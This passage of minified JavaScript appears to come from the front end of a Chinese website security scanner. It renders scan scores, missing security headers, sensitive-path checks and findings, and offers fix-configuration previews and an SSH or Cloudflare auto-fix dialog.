style="padding:14px;color:#c75450;font-size:13px">错误：'+k(yt(We(a)))+"</div>")}catch(r){s&&(s.innerHTML='<div style="padding:14px;color:#c75450;font-size:13px">错误：'+k(yt(r))+"</div>")}finally{t&&(t.disabled=!1,t.textContent="重新扫描")}}function Ja(e){let t=document.getElementById("public-report-content");if(!t)return;let i=e.score||0,s=i>=80?"#73c990":i>=50?"#f0a732":"#c75450",r="#3c3f41",a=e.findings||[],o=e.summary||{high:0,medium:0,low:0},n=[];o.high&&n.push(o.high+" 高风险"),o.medium&&n.push(o.medium+" 中风险"),o.low&&n.push(o.low+" 低风险");let l=e.waf,u=Array.isArray(e.waf_list)?e.waf_list:null,g="未检测到 WAF";u&&u.length?g=u.map(function(x){return typeof x=="string"?x:x&&x.name||""}).filter(Boolean).join("、"):Array.isArray(l)&&l.length?g=l.map(function(x){return typeof x=="string"?x:x&&x.name||""}).filter(Boolean).join("、"):typeof l=="string"&&l.trim()&&(g=l.trim());let c=e.raw_headers||{},p=Object.keys(c),v=[];["strict-transport-security","content-security-policy","x-frame-options","x-content-type-options"].forEach(function(x){p.some(function(w){return w.toLowerCase()===x})||v.push(x)});let b=e.sensitive_paths||[],h="";b.length>0?h=b.slice(0,5).map(function(x){let w=x.exposed?"暴露":"安全";return'<div style="display:flex;align-items:center;justify-content:space-between;padding:4px 8px;font-size:12px;border-bottom:1px solid var(--border)"><code style="color:#a5b4fc">/'+x.path+"</code><span>"+w+"</span></div>"}).join(""):h='<div style="font-size:12px;color:var(--text-secondary);padding:4px">已扫描 '+(e.sensitive_checked||0)+" 个常见敏感路径，未发现暴露</div>";let m="";m+='<div style="background:'+r+";border:1px solid #555555;border-left:3px solid "+s+';border-radius:2px;padding:14px;margin-top:12px;display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:10px">',m+='<div><div style="font-size:13px;color:var(--text-secondary)">实时扫描结果</div>',e.note&&(m+='<div style="font-size:12px;color:#f0a732;margin-top:2px">'+k(e.note)+"</div>"),m+='<div style="font-size:14px;font-weight:600;margin-top:2px">'+e.final_url+"</div>";let y=e.risk_level_zh||e.risk_level||"未知";if(m+='<div style="font-size:12px;color:var(--text-secondary);margin-top:2px">HTTPS: '+(e.is_https?"是":"否")+" · WAF: "+g+' · 风险等级: <strong style="color:'+s+'">'+y+"</strong></div></div>",m+='<div style="text-align:right"><div style="font-size:32px;font-weight:700;color:'+s+'">'+i+"</div>",m+='<div style="font-size:12px;color:var(--text-secondary)">/ 100 分</div></div>',m+="</div>",e.is_cached&&(m+='<div style="background:#313335;border:1px solid #555555;border-radius:2px;padding:8px 12px;margin-top:8px;font-size:12px;color:#f0a732">'+k(e.note||"当前展示缓存扫描数据")+"</div>"),m+='<div style="display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-top:10px">',m+='<div style="background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:8px;text-align:center"><div style="font-size:18px;font-weight:700;color:#c75450">'+o.high+'</div><div style="font-size:12px;color:var(--text-secondary)">高风险</div></div>',m+='<div style="background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:8px;text-align:center"><div style="font-size:18px;font-weight:700;color:#f0a732">'+o.medium+'</div><div style="font-size:12px;color:var(--text-secondary)">中风险</div></div>',m+='<div style="background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:8px;text-align:center"><div style="font-size:18px;font-weight:700;color:#4b6eaf">'+o.low+'</div><div style="font-size:12px;color:var(--text-secondary)">低风险</div></div>',m+="</div>",m+='<details style="margin-top:12px"><summary style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">真实证据 1：服务器实际响应头（点击展开）</summary>',m+='<div style="margin-top:6px;background:#0f172a;color:#e2e8f0;border-radius:2px;padding:10px;font-family:monospace;font-size:12px;max-height:200px;overflow-y:auto" class="response-headers-list">',p.slice(0,15).forEach(function(x){let w=String(c[x]);m+='<div class="response-header-row"><span style="color:#a5b4fc" class="response-header-name">'+x+'</span>: <span class="response-header-value">'+k(w)+"</span></div>"}),p.length>15&&(m+='<div style="color:#64748b;margin-top:4px">... 还有 '+(p.length-15)+" 个</div>"),m+="</div></details>",m+='<details style="margin-top:8px" open><summary style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">真实证据 2：缺失关键安全头（'+v.length+" 个）</summary>",v.length===0?m+='<div style="margin-top:6px;padding:8px;font-size:12px;color:#73c990">关键安全头已全部配置</div>':(m+='<div style="margin-top:6px;padding:8px;font-size:12px">',v.forEach(function(x){m+="缺失: "+x+"<br>"}),m+="</div>"),m+="</details>",m+='<details style="margin-top:8px"><summary style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">真实证据 3：敏感文件探测</summary>',m+='<div style="margin-top:6px">'+h+"</div></details>",a.length>0&&(m+='<details style="margin-top:8px" open><summary style="cursor:pointer;font-size:13px;font-weight:600;padding:6px;background:var(--bg);border-radius:2px">详细问题列表（'+a.length+" 项）</summary>",m+='<div style="margin-top:6px;max-height:280px;overflow-y:auto">',a.forEach(function(x){let w=x.severity==="high"?"#c75450":x.severity==="medium"?"#f0a732":"#4b6eaf",I=x.severity==="high"?"高":x.severity==="medium"?"中":"低",C=x.fix||x.recommendation||"";m+='<div data-finding-name="'+k(x.name||"")+'" data-severity="'+(x.severity||"low")+'" data-owasp="'+k(x.owasp||"")+'" data-detail="'+k(x.detail||"")+'" data-fix="'+k(C)+'" style="padding:8px;margin-bottom:6px;border-left:3px solid '+w+';background:var(--bg);border-radius:2px">',m+='<div style="display:flex;align-items:center;justify-content:space-between;gap:6px"><div style="font-size:13px;font-weight:600">'+k(x.name||"")+"</div>",m+='<span style="font-size:11px;padding:2px 6px;border-radius:2px;background:'+w+';color:#fff">'+I+"</span>";let M={critical:"P0",high:"P1",medium:"P2",low:"P3"}[x.severity]||"P3",D={P0:"#c75450",P1:"#f0a732",P2:"#f0a732",P3:"#73c990"};m+='<span style="font-size:11px;padding:2px 6px;border-radius:2px;background:#2b2b2b;color:'+D[M]+";font-weight:600;margin-left:6px;border:1px solid "+D[M]+'">'+M+"</span></div>";let F=["sqli","xss","csrf","ssti","open_redirect","cmdi","traversal","deserialization","ssrf","xxe","idor","info_leak","auth_weakness","bruteforce_protection","unauthorized_access","api_auth_missing","sensitive_config_exposure","clickjacking","file_upload","logic_bypass"],W=String(x.type||"").toLowerCase();F.indexOf(W)>=0&&(m+='<div style="margin-top:4px"><span style="font-size:11px;padding:2px 8px;border-radius:2px;background:#2b2b2b;color:#c75450;font-weight:600;border:1px solid #c75450">代码层漏洞</span></div>'),x.owasp&&(m+='<div style="font-size:11px;color:#a5b4fc;margin-top:2px">OWASP: '+x.owasp+"</div>"),x.detail&&(m+='<div style="font-size:12px;color:var(--text-secondary);margin-top:4px">'+k(x.detail)+"</div>"),x.recommendation&&(m+='<div style="font-size:12px;color:#73c990;margin-top:4px">建议：'+k(x.recommendation)+"</div>"),C&&(m+='<details style="margin-top:6px"><summary style="cursor:pointer;font-size:12px;color:var(--primary);font-weight:600">建议</summary>',m+='<pre style="margin-top:4px;padding:8px;background:#0f172a;color:#a7f3d0;border-radius:2px;font-size:12px;line-height:1.4;overflow-x:auto;white-space:pre-wrap;word-break:break-all">'+k(C)+"</pre>",m+="</details>"),C&&(x&&x.verify_steps&&x.verify_steps.length>0?(m+='<details style="margin-top:6px"><summary style="cursor:pointer;font-size:12px;color:var(--success);font-weight:600">如何验证修复</summary>',m+='<div style="margin-top:6px;display:flex;flex-direction:column;gap:5px">',x.verify_steps.forEach(function(ee,E){m+='<div style="font-size:11px;padding:5px 8px;background:#2b2b2b;border-radius:2px;border-left:2px solid #73c990">',m+='<div style="font-weight:600;color:var(--text-primary)">第'+(E+1)+"步："+k(ee.method||"")+"</div>",ee.expect&&(m+='<div style="color:var(--text-secondary);margin-top:2px">预期：'+k(ee.expect)+"</div>"),m+="</div>"}),m+="</div></details>"):m+='<div style="margin-top:6px;font-size:12px;color:var(--primary)">验证方法：复测后重新扫描该网站，查看此项是否消失或评分是否提升。</div>'),m+='<div style="margin-top:4px;font-size:11px;color:var(--text-secondary)">说明：如认为此项需要复测，可结合建议、响应证据和二次扫描结果综合判断。</div>',m+="</div>"}),m+="</div></details>"),e&&e.fixes&&Object.keys(e.fixes).length>0){let x=e.fixes,w={nginx:"Nginx",apache:"Apache",express:"Express",flask:"Flask",spring_boot:"Spring Boot",cloudflare:"Cloudflare",python:"Python",nodejs:"Node.js"},C=["nginx","apache","express","flask","spring_boot","cloudflare","nodejs","python"].filter(function(P){return x[P]&&x[P].length>0});C.length>0&&(m+='<div style="margin-top:12px;padding:14px;border:1px solid #73c990;background:#2b2b2b;border-radius:2px">',m+='<div style="font-size:14px;font-weight:600;margin-bottom:8px;color:#73c990">完整建议（'+C.length+" 种平台）</div>",m+='<div style="display:flex;gap:4px;margin-bottom:10px;flex-wrap:wrap">',C.forEach(function(P,M){let D=M===0;m+=`<button onclick="switchPublicFixTab('`+P+`')" id="pub-fix-tab-`+P+'" style="padding:4px 10px;border-radius:2px;border:1px solid '+(D?"var(--success)":"var(--border)")+";background:"+(D?"var(--success)":"transparent")+";color:"+(D?"#fff":"var(--text-secondary)")+';cursor:pointer;font-size:12px">'+w[P]+"</button>"}),m+="</div>",C.forEach(function(P,M){let D=M===0?"block":"none",F=x[P];m+='<div id="pub-fix-pane-'+P+'" style="display:'+D+';max-height:240px;overflow-y:auto;background:#2b2b2b;color:#bbbbbb;padding:10px;border-radius:2px;font-size:12px;line-height:1.5;border:1px solid #555555">',F.forEach(function(W,ee){let E=typeof W=="string"?W:W&&W.code?W.code:String(W);m+='<div style="margin-bottom:8px;padding-bottom:8px;border-bottom:1px dashed #555555">',m+='<div style="color:#808080;font-size:11px;margin-bottom:2px"># '+(ee+1)+"</div>",m+='<pre style="margin:0;white-space:pre-wrap;word-break:break-all">'+k(E)+"</pre>",m+="</div>"}),m+="</div>"}),m+="</div>")}m+='<div style="margin-top:12px;display:flex;gap:8px;flex-wrap:wrap">',m+=`<button onclick="navigateTo('fixer')" style="background:var(--primary);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">用修复器生成补丁</button>`,le()?m+='<button onclick="doPublicDemoFix()" style="background:var(--primary-dark,#4f46e5);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">生成修复配置并预览</button>':m+=`<button onclick="navigateTo('profile')" style="background:var(--bg);color:var(--text);border:1px solid var(--border);padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px">登录后获取修复配置</button>`,m+="</div>",t.innerHTML=m}function Ka(e){document.querySelectorAll('[id^="pub-fix-pane-"]').forEach(function(s){s.style.display="none"});let t=document.getElementById("pub-fix-pane-"+e);t&&(t.style.display="block"),document.querySelectorAll('[id^="pub-fix-tab-"]').forEach(function(s){s.style.background="transparent",s.style.color="var(--text-secondary)",s.style.border="1px solid var(--border)"});let i=document.getElementById("pub-fix-tab-"+e);i&&(i.style.background="var(--success)",i.style.color="#fff",i.style.border="1px solid var(--success)")}async function Ya(){let e=document.getElementById("public-report-content");if(!e)return;let t=[];if(e.querySelectorAll("[data-finding-name]").forEach(function(i){t.push({name:i.getAttribute("data-finding-name"),severity:i.getAttribute("data-severity")||"low",owasp:i.getAttribute("data-owasp")||"",detail:i.getAttribute("data-detail")||"",fix:i.getAttribute("data-fix")||""})}),t.length===0){z("没有发现需要修复的问题");return}try{if(!(le()&&window._lastScanId)){if(le()){let i=document.getElementById("public-report-host")?document.getElementById("public-report-host").value:"https://example.com",s=await Wi({url:i,depth:"standard",authorized:!!(document.getElementById("auth-check-step1")&&document.getElementById("auth-check-step1").checked||document.getElementById("auth-check")&&document.getElementById("auth-check").checked)});s&&s._status>=200&&s._status<300&&s.scan_id&&(window._lastScanId=s.scan_id)}}}catch{}try{let i={findings:t};window._lastScanId&&(i.scan_id=window._lastScanId);let s=await fe("/api/simulate-fix",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(i)}),r=await s.json();if(!s.ok){z("生成修复配置失败");return}gr(r)}catch(i){z("网络错误："+(i.message||i))}}function gr(e){try{let t=document.getElementById("public-report-content");if(!t)return;if(!e||typeof e!="object"){t.innerHTML='<div class="card"><p style="color:var(--danger)">修复对比数据无效</p></div>';return}let i="";i+='<div style="display:flex;align-items:center;justify-content:space-between;margin-top:8px">',i+='<h3 style="margin:0;font-size:16px">修复效果预览</h3>',i+='<button onclick="loadPublicDemo()" style="background:none;border:1px solid var(--border);color:var(--text);padding:5px 12px;border-radius:2px;cursor:pointer;font-size:12px">← 返回报告</button>',i+="</div>",i+='<div style="background:#3c3f41,rgba(75,110,175,0.08));border:1px solid rgba(16,185,129,0.3);border-radius:2px;padding:14px;margin-top:12px">',i+='<div style="font-size:14px;font-weight:600;color:#73c990">'+e.summary+"</div>",i+="</div>",i+='<div style="display:grid;grid-template-columns:1fr auto 1fr;gap:12px;align-items:center;margin-top:14px">',i+='<div style="text-align:center;background:var(--bg);border:1px solid var(--border);border-radius:2px;padding:14px">',i+='<div style="font-size:12px;color:var(--text-secondary)">复测前</div>',i+='<div style="font-size:36px;font-weight:700;color:#c75450;margin-top:4px">'+e.before_score+"</div>",i+="</div>",i+='<div style="text-align:center;color:#73c990;font-size:24px;font-weight:700">→</div>',i+='<div style="text-align:center;background:rgba(16,185,129,0.08);border:2px solid #73c990;border-radius:2px;padding:14px">',i+='<div style="font-size:12px;color:#73c990">复测后</div>',i+='<div style="font-size:36px;font-weight:700;color:#73c990;margin-top:4px">'+e.after_score+"</div>",i+='<div style="font-size:12px;color:#73c990;margin-top:2px">+ '+e.delta+" 分</div>",i+="</div>",i+="</div>",i+='<h4 style="font-size:14px;margin:14px 0 8px">修复项清单（'+e.fixed_count+" 项）</h4>",i+='<div style="max-height:300px;overflow-y:auto">',e.fixed_items.forEach(function(s,r){let a=s.severity==="high"?"#c75450":s.severity==="medium"?"#f0a732":"#4b6eaf",o=s.severity==="high"?"高":s.severity==="medium"?"中":"低";i+='<div style="display:flex;align-items:flex-start;gap:8px;padding:8px;margin-bottom:6px;background:var(--bg);border-radius:2px;border-left:3px solid '+a+'">',i+='<div style="font-size:14px;font-weight:600;color:#73c990;min-width:24px">'+(r+1)+".</div>",i+='<div style="flex:1"><div style="display:flex;align-items:center;gap:6px"><span style="font-size:12px;font-weight:600">'+k(s.name||"")+"</span>",i+='<span style="font-size:11px;padding:1px 5px;border-radius:2px;background:'+a+';color:#fff">'+o+"</span>",s.owasp&&(i+='<span style="font-size:11px;color:#a5b4fc">'+k(s.owasp)+"</span>"),i+="</div>",s.fix&&(i+='<div style="font-size:12px;color:var(--text-secondary);margin-top:4px;font-family:monospace;background:#0f172a;color:#e2e8f0;padding:6px;border-radius:2px;overflow-x:auto;white-space:pre">'+k(s.fix).substring(0,200)+"</div>"),i+="</div></div>"}),i+="</div>",i+='<div style="margin-top:12px;display:flex;gap:8px;flex-wrap:wrap">',le()?(i+=`<button onclick="navigateTo('fixer')" style="background:var(--primary);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">进入修复器获取完整补丁</button>`,i+=`<button onclick="showAutoFixDialog('`+(window._lastScanId||"")+"', "+(e.fixed_count||0)+')" style="background:#73c990;color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">应用修复</button>'):i+=`<button onclick="navigateTo('profile')" style="background:var(--primary);color:#fff;border:none;padding:8px 14px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:600">登录后获取完整补丁代码</button>`,i+="</div>",t.innerHTML=i}catch(t){console.error("renderFixComparison error:",t);let i=document.getElementById("public-report-content");i&&(i.innerHTML='<div class="card"><p style="color:var(--danger)">渲染修复对比失败: '+k(t.message||String(t))+"</p></div>")}}function Qa(e,t){try{if(document.getElementById("auto-fix-dialog"))return;if(!e){z("请先完成一次扫描");return}let i="";i+='<div style="position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.6);z-index:9999;display:flex;align-items:center;justify-content:center;padding:20px" onclick="if(event.target===this)closeAutoFixDialog()">',i+='<div style="background:var(--surface);border-radius:2px;max-width:540px;width:100%;padding:22px;box-shadow:0 20px 60px rgba(0,0,0,0.4)">',i+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:14px">',i+='<h3 style="margin:0;font-size:18px">生成修复配置 '+t+" 项问题</h3>",i+='<button onclick="closeAutoFixDialog()" style="background:none;border:none;font-size:22px;cursor:pointer;color:var(--text-secondary)">×</button>',i+="</div>",i+='<div style="background:rgba(75,110,175,0.08);border:1px solid rgba(75,110,175,0.3);border-radius:2px;padding:12px;margin-bottom:16px;font-size:12px;color:var(--text-secondary)">',i+="<b>安全说明</b>：凭证仅在本请求中使用，不保存到数据库。<br>",i+="<b>修复流程</b>：连接 → 备份 → 写配置 → nginx -t 测试 → reload → 验证头<br>",i+="<b>失败回滚</b>：如 nginx -t 失败，自动停止不会 reload<br>",i+="<b>零停机</b>：用 reload 而非 restart",i+="</div>",i+='<div style="margin-bottom:14px">',i+='<label style="font-size:13px;font-weight:600;display:block;margin-bottom:8px">修复方式</label>',i+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px">',i+='<label style="background:var(--bg);border:2px solid var(--primary);border-radius:2px;padding:10px;cursor:pointer;text-align:center" id="opt-ssh">',i+='<input type="radio" name="auto-fix-method" value="ssh" checked style="display:none">',i+='<div style="font-size:20px;color:var(--text-secondary)">SSH</div>',i+='<div style="font-size:12px;font-weight:600;margin-top:4px">SSH 登录服务器</div>',i+='<div style="font-size:11px;color:var(--text-secondary)">需服务器 SSH 账号</div>',i+="</label>",i+='<label style="background:var(--bg);border:2px solid var(--border);border-radius:2px;padding:10px;cursor:pointer;text-align:center" id="opt-cf">',i+='<input type="radio" name="auto-fix-method" value="cloudflare" style="display:none">',i+='<div style="font-size:20px;color:var(--text-secondary)">CF</div>',i+='<div style="font-size:12px;font-weight:600;margin-top:4px">Cloudflare API</div>',i+='<div style="font-size:11px;color:var(--text-secondary)">只需 API 令牌</div>',i+="</label>",i+="</div>",i+="</div>",i+='<div id="ssh-form">',i+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-bottom:8px">',i+='<div><label style="font-size:12px;color:var(--text-secondary)">服务器 IP/域名</label><input id="af-host" type="text" placeholder="192.168.1.100" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+='<div><label style="font-size:12px;color:var(--text-secondary)">SSH 端口</label><input id="af-port" type="number" value="22" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+="</div>",i+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-bottom:8px">',i+='<div><label style="font-size:12px;color:var(--text-secondary)">SSH 用户名</label><input id="af-user" type="text" value="root" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+='<div><label style="font-size:12px;color:var(--text-secondary)">平台</label><select id="af-platform" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"><option value="nginx">Nginx</option><option value="apache">Apache</option></select></div>',i+="</div>",i+='<div style="margin-bottom:12px"><label style="font-size:12px;color:var(--text-secondary)">SSH 密码 <span style="color:#c75450">*（仅本次使用，不保存）</span></label><input id="af-pass" type="password" placeholder="••••••" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+="</div>",i+='<div id="cf-form" style="display:none">',i+='<div style="margin-bottom:8px"><label style="font-size:12px;color:var(--text-secondary)">Cloudflare API 令牌</label><input id="af-cf-token" type="password" placeholder="Cloudflare 令牌" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+='<div style="margin-bottom:12px"><label style="font-size:12px;color:var(--text-secondary)">Zone（域名，如 example.com）</label><input id="af-cf-zone" type="text" placeholder="示例.com" style="width:100%;padding:8px;border:1px solid var(--border);border-radius:2px;background:var(--bg);color:var(--text);font-size:12px"></div>',i+="</div>",i+='<label style="display:flex;gap:8px;align-items:center;margin-top:10px;font-size:12px;color:var(--text-secondary)"><input id="af-apply" type="checkbox"> 我已审核补丁，允许远程写入并重载服务</label>',i+=`<button onclick="executeAutoFix('`+e+`')" style="width:100%;background:#73c990;color:#fff;border:none;padding:12px;border-radius:2px;cursor:pointer;font-size:14px;font-weight:600;margin-top:8px">生成修复配置 / 执行已审核变更</button>`,i+='<div id="af-result" style="margin-top:14px"></div>',i+="</div></div>";let s=document.createElement("div");s.id="auto-fix-dialog",s.innerHTML=i,document.body.appendChild(s),setTimeout(function(){document.querySelectorAll('input[name="auto-fix-method"]').forEach(function(a){a.addEventListener("change",function(){let o=document.getElementById("ssh-form"),n=document.getElementById("cf-form"),l=document.getElementById("opt-ssh"),u=document.getElementById("opt-cf");this.value==="ssh"?(o.style.display="block",n.style.display="none",l.style.borderColor="var(--primary)",u.style.borderColor="var(--border)"):(o.style.display="none",n.style.display="block",l.style.borderColor="var(--border)",u.style.borderColor="var(--primary)")})})},50)}catch(i){console.error("showAutoFixDialog error:",i),z("打开修复配置对话框失败: "+(i.message||String(i)),"error")}}function eo(){let e=document.getElementById("auto-fix-dialog");e&&e.remove()}async function to(e){let t=document.querySelector('input[name="auto-fix-method"]:checked');if(!t){z("请选择修复方式","error");return}let i=t.value,s=document.getElementById("af-result");if(s){s.innerHTML='<div style="background:var(--bg);border-radius:2px;padding:12px;font-size:12px;color:var(--text-secondary)">正在连接服务器并执行修复，请稍候...</div>';try{let r={scan_id:e,apply:!!(document.getElementById("af-apply")&&document.getElementById("af-apply").checked)};if(i==="ssh"){if(r.credentials={host:document.getElementById("af-host").value.trim(),port:parseInt(document.getElementById("af-port").value)||22,username:document.getElementById("af-user").value.trim()||"root",password:document.getElementById("af-pass").value,platform:document.getElementById("af-platform").value},!r.credentials.host||!r.credentials.password){s.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px;color:#c75450">错误：请填写服务器 IP 和密码</div>';return}}else if(r.cf_token=document.getElementById("af-cf-token").value.trim(),r.cf_zone=document.getElementById("af-cf-zone").value.trim(),!r.cf_token||!r.cf_zone){s.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px;color:#c75450">错误：请填写 CF 令牌 和 Zone</div>';return}let o=await fe(i==="ssh"?"/api/auto-fix":"/api/auto-fix-via-cloudflare",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(r)}),n=await o.json();if(!o.ok||!n.success){s.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px"><b>修复失败</b><br><pre style="margin:6px 0 0;font-size:12px;white-space:pre-wrap">'+k(JSON.stringify(n,null,2))+"</pre></div>";return}let l='<div style="background:rgba(16,185,129,0.1);border:1px solid #73c990;border-radius:2px;padding:12px">';l+='<div style="font-size:14px;font-weight:600;color:#73c990;margin-bottom:8px">'+(n.dry_run?"修复配置已生成（未写入服务器）":"修复成功")+"</div>",n.next_step&&(l+='<div style="font-size:12px;color:var(--text-secondary);margin-bottom:8px">'+k(n.next_step)+"</div>"),n.patch&&(l+='<pre style="max-height:220px;overflow:auto;background:#0f172a;color:#d1d5db;padding:8px;font-size:11px;white-space:pre-wrap">'+k(n.patch)+"</pre>"),n.host&&(l+='<div style="font-size:12px;color:var(--text-secondary)">服务器: '+k(n.host)+"</div>"),n.config_path&&(l+='<div style="font-size:12px;color:var(--text-secondary)">配置: '+k(n.config_path)+" ("+n.patch_size_bytes+" 字节)</div>"),n.config_test_ok!==void 0&&(l+='<div style="font-size:12px;color:'+(n.config_test_ok?"#73c990":"#c75450")+'">nginx -t: '+(n.config_test_ok?"配置合法":"配置错误，已停止 reload")+"</div>"),n.verified_headers&&n.verified_headers.length>0&&(l+='<div style="font-size:12px;font-weight:600;margin-top:8px">已验证的安全头：</div>',n.verified_headers.slice(0,6).forEach(function(u){l+='<div style="font-size:11px;font-family:monospace;background:#0f172a;color:#73c990;padding:4px;border-radius:3px;margin-top:2px">'+k(u)+"</div>"})),n.applied!==void 0&&(l+='<div style="font-size:12px;margin-top:8px">Cloudflare: '+n.applied+"/"+n.total+" 头已应用</div>"),l+='<button onclick="closeAutoFixDialog();loadHistory&&loadHistory()" style="width:100%;margin-top:10px;background:var(--primary);color:#fff;border:none;padding:8px;border-radius:2px;cursor:pointer;font-size:12px">完成</button>',l+="</div>",s.innerHTML=l,z("修复配置已应用。已验证 "+(n.verified_headers?n.verified_headers.length:0)+" 个安全头")}catch(r){s.innerHTML='<div style="background:#3c3f41;border:1px solid #c75450;border-radius:2px;padding:12px;font-size:12px">错误：网络错误: '+k(r.message||String(r))+"</div>"}}}const io=new Set(["example.com","www.example.com","example.org","iana.org","www.iana.org","httpbin.org","testphp.vulnweb.com"]);function vr(e){const t=pt(String(e||"").trim()).toLowerCase();return!!t&&io.has(t)}function hr(){const e=document.getElementById("scan-url");return e?String(e.value||"").trim():""}function no(){if(!le()&&!vr(hr())){z("请先登录"),Ae("profile");return}let e=document.getElementById("batch-scan-modal");e&&(e.style.display="flex");let t=document.getElementById("batch-results");t&&(t.innerHTML="")}function ro(){let e=document.getElementById("batch-scan-modal");e&&(e.style.display="none")}async function so(){let e=(document.getElementById("batch-urls").value||"").trim();if(!e){z("请输入至少 1 个 URL");return}let t=e.split(/\r?\n/).map(function(n){return n.trim()}).filter(Boolean);if(t.length>5){z("最多 5 个 URL");return}let i=document.getElementById("batch-auth-check");if(!i||!i.checked){z("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}let s=document.getElementById("batch-deep"),r=s?s.checked:!1,a=document.getElementById("batch-go-btn");a&&(a.disabled=!0,a.textContent="扫描中…");let o=document.getElementById("batch-results");if(!o){a&&(a.disabled=!1,a.textContent="开始批量扫描");return}o.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary);font-size:13px">正在扫描 '+t.length+" 个目标…</div>";try{let n=await fe("/api/batch-scan",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({urls:t,deep:r,authorized:!!(i&&i.checked)})}),l=await n.json();if(!n.ok){o.innerHTML='<div style="color:#c75450;padding:10px">错误：'+k(yt(We(l)))+"</div>";return}let u='<div style="font-size:13px;font-weight:600;margin-bottom:8px">扫描完成 · '+l.count+" 个目标</div>";l.results.forEach(function(g,c){let p=g.ok?g.score>=80?"#73c990":g.score>=50?"#f0a732":"#c75450":"#808080",v=g.ok?g.score>=80?"rgba(16,185,129,0.1)":g.score>=50?"rgba(240,167,50,0.1)":"rgba(199,84,80,0.1)":"rgba(156,163,175,0.1)";u+='<div style="background:'+v+';border-radius:2px;padding:10px;margin-bottom:8px;display:flex;align-items:center;justify-content:space-between;gap:10px">',u+='<div style="flex:1;min-width:0">',u+='<div style="font-size:12px;color:var(--text-secondary);overflow:hidden;text-overflow:ellipsis;white-space:nowrap">'+(c+1)+". "+g.url+"</div>",g.ok?u+='<div style="font-size:12px;color:var(--text-secondary);margin-top:3px">高 '+g.high+" · 中 "+g.medium+" · 低 "+g.low+"</div>":u+='<div style="font-size:12px;color:#c75450;margin-top:3px">错误：'+(g.error||"失败")+"</div>",u+="</div>",g.ok?u+='<div style="font-size:20px;font-weight:700;color:'+p+'">'+g.score+"</div>":u+='<div style="font-size:12px;color:#808080">无评分</div>',u+="</div>"}),o.innerHTML=u,z("批量体检完成")}catch(n){o.innerHTML='<div style="color:#c75450;padding:10px">网络错误：'+(n.message||n)+"</div>"}finally{a&&(a.disabled=!1,a.textContent="开始批量体检")}}function Ji(e){try{let t=document.getElementById("scan-url"),i=t?t.value.trim():"";if(!i){z("请输入目标网址");return}let s=document.getElementById("auth-check-step1");if(!s||!s.checked){z("请确认你拥有该域名或已获得授权。未经授权的安全扫描可能违反法律法规。");return}try{let o=new Date().toISOString();localStorage.setItem("vs_auth_checked_at",o),le()&&fe("/api/scan-auth-log",{method:"POST",body:JSON.stringify({authorized_at:o})}).catch(function(){})}catch{}if(/^https?:\/\//i.test(i)||(i="https://"+i,t&&(t.value=i)),!le()){z("请先登录"),Ae("profile");return}let r=document.getElementById("auth-check");if(s&&r&&s.checked){r.checked=!0;let o=document.getElementById("scan-btn");o&&(o.disabled=!1)}let a=document.getElementById("scan-url-confirmed");a&&(a.value=i),At(),Ki()}catch(t){console.error("startScanDirect error:",t),Se=!1,ue("scan-btn",!1),ue("scan-btn-step1",!1),z("启动失败："+(t.message||String(t)))}}function mt(){let e=document.getElementById("scan-url"),i=!!(e?e.value.trim():""),s=document.getElementById("auth-check-step1"),r=document.getElementById("auth-check"),a=document.getElementById("scan-btn-step1"),o=document.getElementById("scan-btn"),n=i&&le(),l=i&&!!(r&&r.checked);a&&(a.disabled=!n),o&&(o.disabled=!l),s&&s.checked&&a&&a.disabled&&(a.disabled=!1)}function At(){try{mt()}catch{}setTimeout(function(){try{mt()}catch{}},100),setTimeout(function(){try{mt()}catch{}},500)}function ao(e){let t=document.getElementById(e);if(!t)return;let 